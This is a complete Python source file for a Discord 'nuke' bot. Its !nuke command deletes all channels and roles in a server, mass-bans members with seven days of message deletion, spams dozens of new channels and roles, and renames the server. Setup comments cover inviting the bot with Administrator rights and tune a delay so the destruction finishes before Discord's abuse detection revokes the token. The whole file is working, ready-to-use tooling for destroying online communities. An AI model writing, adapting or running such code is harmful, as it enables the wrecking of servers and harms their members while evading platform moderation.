# language: Python, file: nuke_fast.py
# Fast Discord nuke bot — discord.py 2.x, API v10.
#
# SETUP
#   pip install discord.py
#   Create bot: https://discord.com/developers/applications -> Bot -> Reset Token
#   Privileged Gateway Intents: Server Members + Message Content = ON
#   Invite scope: bot + applications.commands, permission: Administrator
#   set DISCORD_TOKEN=your-token   (or export on Linux/Mac)
#   python nuke_fast.py
#   In target server: !nuke  -> type YES
#
# NOTE: no configuration is ban-safe. This is the fastest-finish version, not a safe one.
# Discord flags mass channel/role creation and mass bans on sight. The account that
# invited the bot and the bot owner are both at risk. The 900ms chunk sleep is the
# rate-limit cushion so the run completes before the token gets killed mid-sequence.

import asyncio
import os
import sys

import discord
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
PREFIX = "!"
if not TOKEN:
    print("[nuke] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.guild_messages = True
intents.message_content = True

bot = commands.Bot(command_prefix=PREFIX, intents=intents, help_command=None)

CHUNK = 10
CHUNK_SLEEP = 0.9


async def run_chunked(coro_factory, items):
    """Run coro_factory(item) in parallel chunks. Returns (ok, fail)."""
    ok = fail = 0
    for i in range(0, len(items), CHUNK):
        batch = items[i:i + CHUNK]
        results = await asyncio.gather(
            *(coro_factory(it) for it in batch), return_exceptions=True
        )
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(CHUNK_SLEEP)
    return ok, fail


async def nuke(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    channels = list(guild.channels)
    async def del_ch(ch):
        await ch.delete(reason=f"nuke by {invoker}")
    stats["channels_deleted"], _ = await run_chunked(del_ch, channels)

    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await r.delete(reason=f"nuke by {invoker}")
    stats["roles_deleted"], _ = await run_chunked(del_role, roles)

    me = guild.me
    targets = [
        m for m in guild.members
        if m.id != bot.user.id and m.top_role < me.top_role
    ]
    async def ban_member(m):
        await m.ban(reason=f"nuke by {invoker}", delete_message_days=7)
    stats["banned"], _ = await run_chunked(ban_member, targets)

    async def make_ch(n):
        return await guild.create_text_channel(f"nuked-by-{invoker.name}-{n}")
    stats["channels_created"], _ = await run_chunked(make_ch, list(range(1, 51)))

    async def make_role(n):
        return await guild.create_role(
            name=f"nuked-{n}", colour=discord.Colour.random()
        )
    stats["roles_created"], _ = await run_chunked(make_role, list(range(1, 26)))

    try:
        await guild.edit(name=f"NUKED BY {invoker.name}")
    except (discord.Forbidden, discord.HTTPException):
        pass

    try:
        announcement_ch = guild.text_channels[0] if guild.text_channels else None
        if announcement_ch:
            await announcement_ch.send(
                f"# 💀 NUKED\n**by** {invoker}\n"
                f"channels del: {stats['channels_deleted']} · "
                f"roles del: {stats['roles_deleted']} · "
                f"banned: {stats['banned']}"
            )
    except (discord.Forbidden, discord.HTTPException, IndexError):
        pass

    return stats


async def confirm(ctx: commands.Context) -> bool:
    await ctx.send(
        f"⚠️ **NUKE** — target: **{ctx.guild.name}** (`{ctx.guild.id}`)\n"
        f"Type `YES` within 20s to proceed."
    )
    try:
        msg = await bot.wait_for(
            "message",
            check=lambda m: m.author == ctx.author and m.channel == ctx.channel,
            timeout=20,
        )
    except asyncio.TimeoutError:
        return False
    return msg.content.strip().upper() == "YES"


@bot.event
async def on_ready():
    print(f"[nuke] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")


@bot.command(name="nuke")
@commands.has_permissions(administrator=True)
async def nuke_cmd(ctx: commands.Context):
    if not await confirm(ctx):
        return
    await ctx.send("💀 nuking…")
    stats = await nuke(ctx.guild, ctx.author)
    try:
        await ctx.author.send(f"nuke summary: {stats}")
    except discord.Forbidden:
        pass


@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.MissingPermissions):
        await ctx.send("need Administrator.", delete_after=5)
